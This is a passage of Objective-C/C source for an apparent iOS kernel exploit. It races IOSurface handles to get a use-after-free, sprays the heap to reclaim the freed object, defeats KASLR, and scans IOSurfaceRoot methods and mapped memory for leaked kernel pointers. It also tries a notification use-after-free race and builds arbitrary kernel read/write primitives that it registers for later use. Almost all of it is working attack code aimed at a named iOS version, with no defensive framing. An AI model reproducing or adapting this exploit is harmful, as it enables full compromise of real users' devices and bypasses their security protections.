            size_t alloc = IOSurfaceGetAllocSize(g_fake_surface);
            int w = (int)IOSurfaceGetWidth(g_fake_surface);
            int h = (int)IOSurfaceGetHeight(g_fake_surface);

            HLOG(state, "  probe surface: base=0x%llx alloc=%zu w=%d h=%d",
                 (unsigned long long)(uintptr_t)base, alloc, w, h);

            if (base && (uint64_t)(uintptr_t)base != 0) {
                uint64_t header;
                memcpy(&header, base, 8);
                HLOG(state, "  pixbuf[0..7]=0x%llx", (unsigned long long)header);

                if (header == 0xFEEDFACF00000100ULL || header == 0x0100000FCFFAEDFEULL ||
                    (header & 0xFFFFFFFF) == 0xFEEDFACFULL) {
                    HLOG(state, "  ★ kernel Mach-O header confirmed: 0x%llx", (unsigned long long)header);
                    state->kread_ok = true;
                } else {
                    HLOG(state, "  pixbuf is userspace data (not kernel memory)");
                    HLOG(state, "  → type-isolated zones prevent cross-zone fake IOSurface");
                }
            } else {
                HLOG(state, "  base=NULL — surface not mapped");
            }
            IOSurfaceUnlock(g_fake_surface, kIOSurfaceLockReadOnly, NULL);
        } else {
            HLOG(state, "  IOSurfaceLock failed: 0x%x", kr);
        }
    } else {
        HLOG(state, "  g_fake_surface=NULL — no probe surface available");
    }

    // ── Strategy B: If Strategy A failed, try IOSurface property readback ──
    // After type-zone reclaim, the dangling ref points to a valid IOSurface.
    // Read ALL properties — some internal fields might contain kernel pointers
    // that weren't scrubbed because they come from the kernel object, not API.
    if (!state->kread_ok && g_fake_surface) {
        HLOG(state, "  Strategy B: IOSurface property scan on reclaimed surface...");

        CFDictionaryRef all = IOSurfaceCopyAllValues(g_fake_surface);
        if (all) {
            CFDataRef bin = CFPropertyListCreateData(kCFAllocatorDefault,
                (CFPropertyListRef)all, kCFPropertyListBinaryFormat_v1_0, 0, NULL);
            if (bin) {
                const uint8_t *bytes = CFDataGetBytePtr(bin);
                CFIndex len = CFDataGetLength(bin);
                HLOG(state, "    CopyAllValues: %ld bytes — scanning for kptrs",
                     (long)len);

                for (CFIndex off = 0; off + 7 < len; off += 4) {
                    uint64_t v;
                    memcpy(&v, bytes + off, 8);
                    if ((v & 0xFFFFFFF000000000ULL) == 0xFFFFFFF000000000ULL &&
                        v > 0xFFFFFFF007000000ULL && v < 0xFFFFFFF800000000ULL) {
                        HLOG(state, "    ★ KPTR in props+0x%lx: 0x%llx",
                             (long)off, (unsigned long long)v);
                    }
                }
                CFRelease(bin);
            }
            CFRelease(all);
        }

        uint32_t seed = IOSurfaceGetSeed(g_fake_surface);
        int32_t uc = IOSurfaceGetUseCount(g_fake_surface);
        HLOG(state, "    seed=%u usecount=%d", seed, uc);
    }

    // ── Strategy C: IOKit direct method scan for kernel pointers ──
    if (!state->kread_ok) {
        HLOG(state, "  Strategy C: IOKit method scan (kernel_base=0x%llx)...",
             (unsigned long long)state->kernel_base);

        io_service_t svc = IOServiceGetMatchingService(kIOMasterPortDefault,
            IOServiceMatching("IOSurfaceRoot"));
        if (svc != IO_OBJECT_NULL) {
            io_connect_t conn = 0;
            kern_return_t kr = IOServiceOpen(svc, mach_task_self(), 0, &conn);
            IOObjectRelease(svc);

            if (kr == KERN_SUCCESS && conn) {
                HLOG(state, "    IOSurfaceRoot conn=0x%x", conn);

                // C.1: IOConnectMapMemory64 — shared memory regions
                for (uint32_t mt = 0; mt <= 4; mt++) {
                    mach_vm_address_t maddr = 0;
                    mach_vm_size_t msz = 0;
                    kr = IOConnectMapMemory64(conn, mt, mach_task_self(),
                                              &maddr, &msz, kIOMapAnywhere);
                    if (kr == KERN_SUCCESS && maddr && msz > 0) {
                        HLOG(state, "    C.1 MapMem type=%u: 0x%llx size=0x%llx",
                             mt, (unsigned long long)maddr, (unsigned long long)msz);
                        uint8_t *mp = (uint8_t *)(uintptr_t)maddr;
                        int kptr_count = 0;
                        for (size_t off = 0; off + 7 < (size_t)msz && off < 8192; off += 8) {
                            uint64_t v;
                            memcpy(&v, mp + off, 8);
                            if ((v & 0xFFFFFFF000000000ULL) == 0xFFFFFFF000000000ULL &&
                                v > 0xFFFFFFF007000000ULL && v < 0xFFFFFFF800000000ULL) {
                                HLOG(state, "    ★ KPTR map[%u]+0x%zx: 0x%llx (Δbase=0x%llx)",
                                     mt, off, (unsigned long long)v,
                                     (unsigned long long)(v - state->kernel_base));
                                if (++kptr_count >= 8) break;
                            }
                        }
                        if (kptr_count == 0) {
                            uint64_t first8;
                            memcpy(&first8, mp, 8);
                            HLOG(state, "    map[%u] first8=0x%llx (no kptrs in first 8KB)",
                                 mt, (unsigned long long)first8);
                        }
                        IOConnectUnmapMemory64(conn, mt, mach_task_self(), maddr);
                    } else if (kr != KERN_SUCCESS && kr != (kern_return_t)0xe00002c2) {
                        HLOG(state, "    C.1 MapMem type=%u: kr=0x%x", mt, kr);
                    }
                }

                // C.2: IOConnectCallStructMethod selector scan
                uint32_t sid = g_fake_surface ? IOSurfaceGetID(g_fake_surface) : 0;
                HLOG(state, "    C.2 selector scan (sid=%u)...", sid);

                for (uint32_t sel = 4; sel <= 35; sel++) {
                    if (sel == 1) continue;

                    uint32_t input[16];
                    memset(input, 0, sizeof(input));
                    input[0] = sid;

                    uint8_t output[512];
                    memset(output, 0, sizeof(output));
                    size_t out_sz = sizeof(output);

                    kr = IOConnectCallStructMethod(conn, sel,
                        input, 8, output, &out_sz);
                    if (kr == KERN_SUCCESS && out_sz > 0) {
                        bool found_kptr = false;
                        for (size_t off = 0; off + 7 < out_sz; off += 4) {
                            uint64_t v;
                            memcpy(&v, output + off, 8);
                            if ((v & 0xFFFFFFF000000000ULL) == 0xFFFFFFF000000000ULL &&
                                v > 0xFFFFFFF007000000ULL && v < 0xFFFFFFF800000000ULL) {
                                HLOG(state, "    ★★ KPTR sel%u+0x%zx: 0x%llx (slide_off=0x%llx)",
                                     sel, off, (unsigned long long)v,
                                     (unsigned long long)(v - state->kernel_base));
                                found_kptr = true;
                            }
                        }
                        if (!found_kptr && out_sz >= 8) {
                            uint64_t v0;
                            memcpy(&v0, output, 8);
                            HLOG(state, "    sel%u: %zu bytes, first8=0x%llx",
                                 sel, out_sz, (unsigned long long)v0);
                        }
                    }

                    // Also try with larger input (some selectors need more data)
                    if (sel >= 12) {
                        memset(input, 0, sizeof(input));
                        input[0] = sid;
                        input[1] = 0;
                        memset(output, 0, sizeof(output));
                        out_sz = sizeof(output);
                        kr = IOConnectCallStructMethod(conn, sel,
                            input, 64, output, &out_sz);
                        if (kr == KERN_SUCCESS && out_sz > 8) {
                            for (size_t off = 0; off + 7 < out_sz; off += 4) {
                                uint64_t v;
                                memcpy(&v, output + off, 8);
                                if ((v & 0xFFFFFFF000000000ULL) == 0xFFFFFFF000000000ULL &&
                                    v > 0xFFFFFFF007000000ULL) {
                                    HLOG(state, "    ★★ KPTR sel%u(64B)+0x%zx: 0x%llx",
                                         sel, off, (unsigned long long)v);
                                }
                            }
                        }
                    }
                }

                // C.3: IOConnectCallScalarMethod — some return pointers as scalars
                HLOG(state, "    C.3 scalar method scan...");
                for (uint32_t sel = 0; sel <= 15; sel++) {
                    uint64_t scalar_in[4] = { sid, 0, 0, 0 };
                    uint64_t scalar_out[8] = {0};
                    uint32_t out_cnt = 8;

                    kr = IOConnectCallScalarMethod(conn, sel,
                        scalar_in, 2, scalar_out, &out_cnt);
                    if (kr == KERN_SUCCESS && out_cnt > 0) {
                        for (uint32_t i = 0; i < out_cnt; i++) {
                            if ((scalar_out[i] & 0xFFFFFFF000000000ULL) == 0xFFFFFFF000000000ULL &&
                                scalar_out[i] > 0xFFFFFFF007000000ULL) {
                                HLOG(state, "    ★★ KPTR scalar sel%u[%u]: 0x%llx",
                                     sel, i, (unsigned long long)scalar_out[i]);
                            }
                        }
                        if (out_cnt > 0 && scalar_out[0] != 0) {
                            HLOG(state, "    scalar sel%u: cnt=%u [0]=0x%llx",
                                 sel, out_cnt, (unsigned long long)scalar_out[0]);
                        }
                    }
                }

                // C.4: IORegistryEntry properties on IOSurface service
                io_service_t surf_svc = IOServiceGetMatchingService(kIOMasterPortDefault,
                    IOServiceMatching("IOSurfaceRoot"));
                if (surf_svc != IO_OBJECT_NULL) {
                    CFMutableDictionaryRef props = NULL;
                    kr = IORegistryEntryCreateCFProperties(surf_svc, &props,
                        kCFAllocatorDefault, 0);
                    if (kr == KERN_SUCCESS && props) {
                        CFIndex cnt = CFDictionaryGetCount(props);
                        HLOG(state, "    C.4 IOSurfaceRoot registry: %ld props", (long)cnt);

                        CFDataRef data = CFPropertyListCreateData(kCFAllocatorDefault,
                            props, kCFPropertyListBinaryFormat_v1_0, 0, NULL);
                        if (data) {
                            const uint8_t *bytes = CFDataGetBytePtr(data);
                            CFIndex len = CFDataGetLength(data);
                            HLOG(state, "    registry blob: %ld bytes", (long)len);
                            for (CFIndex off = 0; off + 7 < len; off += 4) {
                                uint64_t v;
                                memcpy(&v, bytes + off, 8);
                                if ((v & 0xFFFFFFF000000000ULL) == 0xFFFFFFF000000000ULL &&
                                    v > 0xFFFFFFF007000000ULL) {
                                    HLOG(state, "    ★ KPTR registry+0x%lx: 0x%llx",
                                         (long)off, (unsigned long long)v);
                                }
                            }
                            CFRelease(data);
                        }
                        CFRelease(props);
                    }
                    IOObjectRelease(surf_svc);
                }

                IOServiceClose(conn);
            }
        } else {
            HLOG(state, "    IOSurfaceRoot service not found");
        }
    }

    // ── Strategy D: IOSurface notification UAF ──
    // Race registerEventNotifier (sel 17) against connection close.
    // On 27.0.1, no torn-down check → dangling client in notification list.
    // Notification delivery dereferences freed client+0xd8 → UAF.
    // Reclaim with fresh connections → async result leaks kernel data.
    if (!state->kread_ok) {
        HLOG(state, "  Strategy D: IOSurface notification UAF (sel 17 race)...");

        notify_uaf_result_t nuaf = {0};
        notify_uaf_run(&nuaf);

        if (nuaf.logbuf_len > 0) {
            int space = HANDLE_KRW_LOG_SIZE - 1 - state->logbuf_len;
            if (space > 0) {
                int copy = nuaf.logbuf_len < space ? nuaf.logbuf_len : space;
                memcpy(state->logbuf + state->logbuf_len, nuaf.logbuf, (size_t)copy);
                state->logbuf_len += copy;
            }
        }

        if (nuaf.uaf_confirmed) {
            HLOG(state, "  ★ notification UAF confirmed!");
            for (int i = 0; i < nuaf.leaked_count; i++) {
                HLOG(state, "    leaked[%d] = 0x%llx", i,
                     (unsigned long long)nuaf.leaked_vals[i]);
                if (nuaf.leaked_vals[i] > 0xfffffff000000000ULL &&
                    nuaf.leaked_vals[i] < 0xffffffffffff0000ULL) {
                    HLOG(state, "    ★ KPTR: 0x%llx",
                         (unsigned long long)nuaf.leaked_vals[i]);
                    state->kread_ok = true;
                }
            }
        } else {
            HLOG(state, "  notification UAF: attempts=%d reg_ok=%d (%s)",
                 nuaf.attempts, nuaf.register_ok,
                 nuaf.success ? "partial" : "no hit");
        }
    }

    if (!state->kread_ok) {
        HLOG(state, "  R/W setup FAILED — all strategies exhausted (A-D)");
        HLOG(state, "  NEXT: need IOKit kptr leak or alternative kR/W vector");
    }

    return state->kread_ok;
}

#pragma mark - Public R/W API

uint64_t handle_krw_read64(uint64_t kaddr) {
    if (!g_fake_surface || !g_spray_carriers) return 0;

    // Update the fake IOSurface address field in the spray
    if (g_rw_carrier_idx >= 0 && g_rw_carrier_idx < g_spray_count &&
        g_spray_carriers[g_rw_carrier_idx]) {

        uint8_t *payload = build_fake_iosurface(kaddr, (uint32_t)g_rw_carrier_idx);
        if (!payload) return 0;

        NSData *data = [NSData dataWithBytesNoCopy:payload
                                            length:IOSURF_KALLOC_ZONE
                                      freeWhenDone:YES];

        char key[32];
        snprintf(key, sizeof(key), "hkrw_rw_%d", g_rw_carrier_idx);
        IOSurfaceSetValue(g_spray_carriers[g_rw_carrier_idx],
                          (__bridge CFStringRef)[NSString stringWithUTF8String:key],
                          (__bridge CFTypeRef)data);

        sched_yield();

        kern_return_t kr = IOSurfaceLock(g_fake_surface, kIOSurfaceLockReadOnly, NULL);
        if (kr != kIOReturnSuccess) return 0;

        uint64_t val = 0;
        void *base = IOSurfaceGetBaseAddress(g_fake_surface);
        if (base) memcpy(&val, base, 8);

        IOSurfaceUnlock(g_fake_surface, kIOSurfaceLockReadOnly, NULL);
        return val;
    }

    return 0;
}

void handle_krw_write64(uint64_t kaddr, uint64_t value) {
    if (!g_fake_surface || !g_spray_carriers) return;

    if (g_rw_carrier_idx >= 0 && g_rw_carrier_idx < g_spray_count &&
        g_spray_carriers[g_rw_carrier_idx]) {

        uint8_t *payload = build_fake_iosurface(kaddr, (uint32_t)g_rw_carrier_idx);
        if (!payload) return;

        NSData *data = [NSData dataWithBytesNoCopy:payload
                                            length:IOSURF_KALLOC_ZONE
                                      freeWhenDone:YES];

        char key[32];
        snprintf(key, sizeof(key), "hkrw_rw_%d", g_rw_carrier_idx);
        IOSurfaceSetValue(g_spray_carriers[g_rw_carrier_idx],
                          (__bridge CFStringRef)[NSString stringWithUTF8String:key],
                          (__bridge CFTypeRef)data);

        sched_yield();

        kern_return_t kr = IOSurfaceLock(g_fake_surface, 0, NULL);
        if (kr != kIOReturnSuccess) return;

        void *base = IOSurfaceGetBaseAddress(g_fake_surface);
        if (base) memcpy(base, &value, 8);

        IOSurfaceUnlock(g_fake_surface, 0, NULL);
    }
}

void handle_krw_read_buf(uint64_t kaddr, void *buf, size_t len) {
    uint8_t *out = (uint8_t *)buf;
    size_t done = 0;
    while (done < len) {
        size_t chunk = len - done;
        if (chunk > 8) chunk = 8;
        uint64_t val = handle_krw_read64(kaddr + done);
        memcpy(out + done, &val, chunk);
        done += chunk;
    }
}

void handle_krw_write_buf(uint64_t kaddr, const void *buf, size_t len) {
    const uint8_t *in = (const uint8_t *)buf;
    size_t done = 0;
    while (done < len) {
        uint64_t val = 0;
        size_t chunk = len - done;
        if (chunk > 8) chunk = 8;
        if (chunk < 8) {
            val = handle_krw_read64(kaddr + done);
        }
        memcpy(&val, in + done, chunk);
        handle_krw_write64(kaddr + done, val);
        done += chunk;
    }
}

#pragma mark - Cleanup

void handle_krw_cleanup(void) {
    if (g_fake_surface) {
        CFRelease(g_fake_surface);
        g_fake_surface = NULL;
    }

    if (g_type_spray) {
        for (int i = 0; i < g_type_spray_count; i++) {
            if (g_type_spray[i]) {
                CFRelease(g_type_spray[i]);
                g_type_spray[i] = NULL;
            }
        }
        free(g_type_spray);
        g_type_spray = NULL;
    }
    g_type_spray_count = 0;

    if (g_spray_carriers) {
        for (int i = 0; i < g_spray_count; i++) {
            if (g_spray_carriers[i]) {
                CFRelease(g_spray_carriers[i]);
                g_spray_carriers[i] = NULL;
            }
        }
        free(g_spray_carriers);
        g_spray_carriers = NULL;
    }
    g_spray_count = 0;
    g_rw_carrier_idx = -1;
}

#pragma mark - Init: Full Pipeline

static void register_primitives(handle_krw_state_t *state) {
    g_kexec.kread64 = handle_krw_read64;
    g_kexec.kwrite64 = handle_krw_write64;
    g_kexec.kread_buf = handle_krw_read_buf;
    g_kexec.kwrite_buf = handle_krw_write_buf;
    g_kexec.kernel_slide = state->kernel_slide;
    g_kexec.kernel_base = state->kernel_base;
    g_kexec.initialized = true;
}

handle_krw_result_t handle_krw_init(handle_krw_state_t *state) {
    memset(state, 0, sizeof(*state));
    uint64_t t0 = hkrw_time_ms();

    HLOG(state, "╔═══════════════════════════════════════════╗");
    HLOG(state, "║  IOSurface Handle Race → Kernel R/W       ║");
    HLOG(state, "║  Target: d94ap / iOS 27.0.1 / arm64e      ║");
    HLOG(state, "╚═══════════════════════════════════════════╝");

    if (!iosurface_race_preflight()) {
        HLOG(state, "PREFLIGHT FAILED: IOSurface not available");
        state->status = HKRW_ERR_PREFLIGHT;
        state->elapsed_ms = hkrw_time_ms() - t0;
        return state->status;
    }

    HLOG(state, "--- Phase 1: Handle Race ---");
    IOSurfaceRef dangling = NULL;
    uint32_t dangling_id = 0;

    if (!run_handle_race(state, &dangling, &dangling_id)) {
        HLOG(state, "race failed after %d attempts", state->race_attempts);
        state->status = HKRW_ERR_RACE_FAILED;
        state->elapsed_ms = hkrw_time_ms() - t0;
        return state->status;
    }

    HLOG(state, "dangling ref captured (id=%u)", dangling_id);

    HLOG(state, "--- Phase 2: Spray ---");
    if (!spray_for_realloc(state, dangling, dangling_id)) {
        HLOG(state, "spray failed");
        state->status = HKRW_ERR_SPRAY_FAILED;
        state->elapsed_ms = hkrw_time_ms() - t0;
        return state->status;
    }

    HLOG(state, "--- Phase 3: KASLR Defeat ---");
    IOSurfaceRef probe = IOSurfaceLookup(dangling_id);
    if (probe) {
        if (defeat_kaslr(state, probe)) {
            HLOG(state, "KASLR defeated: slide=0x%llx base=0x%llx",
                 (unsigned long long)state->kernel_slide,
                 (unsigned long long)state->kernel_base);
        }
        g_fake_surface = probe;
    } else {
        HLOG(state, "surface freed — spray may have reclaimed");
    }

    if (!state->kaslr_defeated) {
        HLOG(state, "KASLR not defeated — attempting blind spray verification");
        state->status = HKRW_ERR_KASLR_FAILED;
        state->elapsed_ms = hkrw_time_ms() - t0;
        return state->status;
    }

    HLOG(state, "--- Phase 4: R/W Primitive ---");
    g_rw_carrier_idx = 0;
    if (setup_rw_primitive(state)) {
        HLOG(state, "R/W primitive established");
        register_primitives(state);
        state->status = HKRW_OK;
    } else {
        HLOG(state, "R/W primitive setup failed — may need offset refinement");
        state->status = HKRW_ERR_PRIMITIVE_FAILED;
    }

    state->elapsed_ms = hkrw_time_ms() - t0;

    HLOG(state, "═══════════════════════════════════════════");
    HLOG(state, "  Result: %s", state->status == HKRW_OK ? "SUCCESS" : "PARTIAL");
    HLOG(state, "  kaslr=%s kread=%s kwrite=%s",
         state->kaslr_defeated ? "YES" : "no",
         state->kread_ok ? "YES" : "no",
         state->kwrite_ok ? "YES" : "no");
    HLOG(state, "  elapsed=%llu ms", (unsigned long long)state->elapsed_ms);
    HLOG(state, "═══════════════════════════════════════════");

    return state->status;
}
